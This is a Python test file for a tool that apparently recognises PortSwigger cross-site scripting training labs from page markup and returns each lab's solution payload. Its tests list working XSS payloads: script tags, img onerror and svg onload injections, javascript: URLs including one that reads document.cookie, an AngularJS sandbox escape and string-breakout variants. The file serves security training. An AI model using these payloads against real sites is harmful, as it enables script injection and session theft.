import re
from pathlib import Path

from app.services.xss_lab_sheet import (
    COMMENT_PROBE,
    LABS,
    SEARCH_PROBE,
    WEBSITE_PROBE,
    blog_back_href,
    decide,
    dom_source_excerpt,
    lab_by_id,
    match_comment_render,
    match_search_probe,
    match_static,
    stored_comment_dom_excerpt,
)

_PLAN = Path(__file__).resolve().parents[2] / "plan" / "xss_portswigger.md"


def _script(body: str) -> str:
    return f"<html><body><script>{body}</script></body></html>"


def test_dom_source_excerpt_quotes_the_script_that_reads_search() -> None:
    inline = _script(
        "var query = (new URLSearchParams(window.location.search)).get('search');"
        "document.write(query);"
    )
    assert "document.write" in (dom_source_excerpt(inline, "search") or "")
    assert dom_source_excerpt(inline, "postId") is None
    external = '<script src="/resources/js/searchResults.js"></script>'
    assert "searchResults.js" in (dom_source_excerpt(external, "search") or "")
    jquery = _script(
        "var returnPath = (new URLSearchParams(window.location.search)).get('returnPath');"
        "$('#backLink').attr('href', returnPath);"
    )
    assert ".attr" in (dom_source_excerpt(jquery, "returnPath") or "")
    stored = "<span id='user-comments'></span><script>\nloadComments('/post/comment')\n</script>"
    assert "loadComments('/post/comment')" in (stored_comment_dom_excerpt(stored) or "")
    external = (
        "<script src='/resources/js/loadCommentsWithVulnerableEscapeHtml.js'></script>"
    )
    assert "loadComments" in (stored_comment_dom_excerpt(external) or "")
    assert stored_comment_dom_excerpt("<script>var x = 1;</script>") is None


def test_sheet_covers_every_lab_in_the_plan_file() -> None:
    text = _PLAN.read_text(encoding="utf-8")
    titles = re.findall(r"(?m)^\*\*(?:Lab: )?(.+?)\*\*", text)
    assert len(titles) == 15
    assert [item.title for item in LABS] == titles
    for payload in (
        "<script>alert(1)</script>",
        '"><svg onload=alert(1)>',
        "<img src=1 onerror=alert(1)>",
        "javascript:alert(document.cookie)",
        '"onmouseover="alert(1)',
        "javascript:alert(1)",
        "'-alert(1)-'",
        "{{$on.constructor('alert(1)')()}}",
        '\\"-alert(1)}//',
        "<><img src=1 onerror=alert(1)>",
        "</script><script>alert(1)</script>",
        "\\'-alert(1)//",
        "${alert(1)}",
    ):
        assert payload in text
        assert any(item.payload == payload for item in LABS)
    assert (
        '"></select><img src=1 onerror=alert(1)>'
        == lab_by_id("dom_select_storeid").payload
    )
    assert urllib_store_id() in text


def urllib_store_id() -> str:
    payload = lab_by_id("dom_select_storeid").payload
    return "storeId=" + payload.replace(" ", "%20")


def test_static_pages_pick_the_sink_lab() -> None:
    pages = {
        "angular_expression": "<body ng-app><script src='/resources/js/angular_1-7-7.js'></script>",
        "reflected_dom": "<script src='/resources/js/searchResults.js'></script>",
        "dom_select_storeid": "<script>var store = new URLSearchParams(window.location.search).get('storeId'); document.write('<select>');</script>",
        "jquery_href": "<a id='backLink' href='/'>back</a><script>$('#backLink').attr('href', params.get('returnPath'));</script>",
        "dom_innerhtml": "<script>var query = new URLSearchParams(window.location.search).get('search'); document.getElementById('searchMessage').innerHTML = query;</script>",
        "dom_document_write": "<script>var query = new URLSearchParams(window.location.search).get('search'); document.write('<img src=/tracker.gif?searchTerms='+query+'>');</script>",
        "stored_dom": "<script>function escapeHTML(html){return html.replace('<','&lt;').replace('>','&gt;');}</script>",
    }
    for lab_id, html in pages.items():
        assert match_static(html).lab_id == lab_id


def test_search_probe_keeps_reflected_labs_apart() -> None:
    probe = SEARCH_PROBE
    cases = {
        "reflected_html": f"<h1>0 search results for '{probe}'</h1>",
        "attribute_angle": (
            f"<h1>0 search results for '{_html_encode(probe)}'</h1>"
            f'<input name="search" value="{probe[:5]}\'">'
        ),
        "js_string_angle": _script(
            f"var searchTerms = '{probe.replace('<', '&lt;')}';"
        ),
        "js_string_escaped_quote": _script(
            "var searchTerms = '"
            + probe.replace("\\", "\\\\").replace("'", "\\'")
            + "';"
        ),
        "js_string_encoded_break": _script(
            "var searchTerms = '" + _js_then_html(probe) + "';"
        ),
        "template_literal": _script(
            "var searchTerms = `" + _unicode_escape(probe) + "`;"
        ),
    }
    for lab_id, html in cases.items():
        found = match_search_probe(html, probe)
        assert found is not None and found.lab_id == lab_id, lab_id


def test_comment_probe_separates_stored_html_from_href() -> None:
    raw = f"<p>{COMMENT_PROBE}</p><a href='{WEBSITE_PROBE}'>author</a>"
    encoded = (
        f"<p>{COMMENT_PROBE.replace('<', '&lt;').replace('>', '&gt;')}</p>"
        f"<a href='{WEBSITE_PROBE}'>author</a>"
    )
    assert match_comment_render(raw).lab_id == "stored_html"
    assert match_comment_render(encoded).lab_id == "stored_href"


def test_decide_prefers_a_static_sink_over_a_search_reflection() -> None:
    page = "<body ng-app><h1>" + SEARCH_PROBE + "</h1></body>"
    assert decide(page, search_html=page).lab_id == "angular_expression"


def test_tracker_after_the_string_does_not_change_the_lab() -> None:
    probe = SEARCH_PROBE
    reflected = "zxq9\\'&quot;&lt;\\`${"
    html = _script(
        "var searchTerms = '"
        + reflected
        + "'; document.write('<img src=\"/resources/images/tracker.gif\">');"
    )
    found = match_search_probe(html, probe)
    assert found is not None and found.lab_id == "js_string_encoded_break"


def test_resolve_page_reads_a_static_sink_without_fetching() -> None:
    from app.services.xss_lab_sheet import resolve_page

    page = "<body ng-app><h1>search</h1></body>"

    def fetch(_url: str) -> str:
        raise AssertionError("static sink does not need a second request")

    found = resolve_page("https://lab.example/?search=test", page, fetch)
    assert found is not None and found.lab_id == "angular_expression"
    assert found.payload == "{{$on.constructor('alert(1)')()}}"


def test_unquoted_search_input_still_selects_the_html_lab() -> None:
    from app.services.xss_lab_sheet import resolve_page

    page = "<form action=/ method=GET><input type=text name=search></form>"
    seen: list[str] = []

    def fetch(url: str) -> str:
        seen.append(url)
        return f"<h1>0 search results for '{SEARCH_PROBE}'</h1>"

    found = resolve_page("https://lab.example/?search=a", page, fetch)
    assert seen
    assert found is not None and found.lab_id == "reflected_html"
    assert found.payload == "<script>alert(1)</script>"


def test_unrelated_page_stays_unmatched() -> None:
    html = "<html><body><form><input name='q' value='hello'></form></body></html>"
    assert decide(html, search_html=html, comment_html=html) is None


def test_confirmation_page_points_back_at_the_blog() -> None:
    html = "<a href='/post?postId=3'>Back to the blog</a>"
    assert blog_back_href(html) == "/post?postId=3"
    assert blog_back_href("<a href='/'>Home</a>") is None
    both = "<a href='/'>Back to Blog</a><a href='/post?postId=3'>Back to blog</a>"
    assert blog_back_href(both) == "/post?postId=3"


def _html_encode(value: str) -> str:
    return (
        value.replace("&", "&amp;")
        .replace("<", "&lt;")
        .replace(">", "&gt;")
        .replace('"', "&quot;")
    )


def _js_then_html(value: str) -> str:
    escaped = value.replace("'", "\\'")
    return _html_encode(escaped)


def _unicode_escape(value: str) -> str:
    mapping = {
        "<": "\\u003c",
        ">": "\\u003e",
        "'": "\\u0027",
        '"': "\\u0022",
        "\\": "\\u005c",
        "`": "\\u0060",
    }
    return "".join(mapping.get(char, char) for char in value)
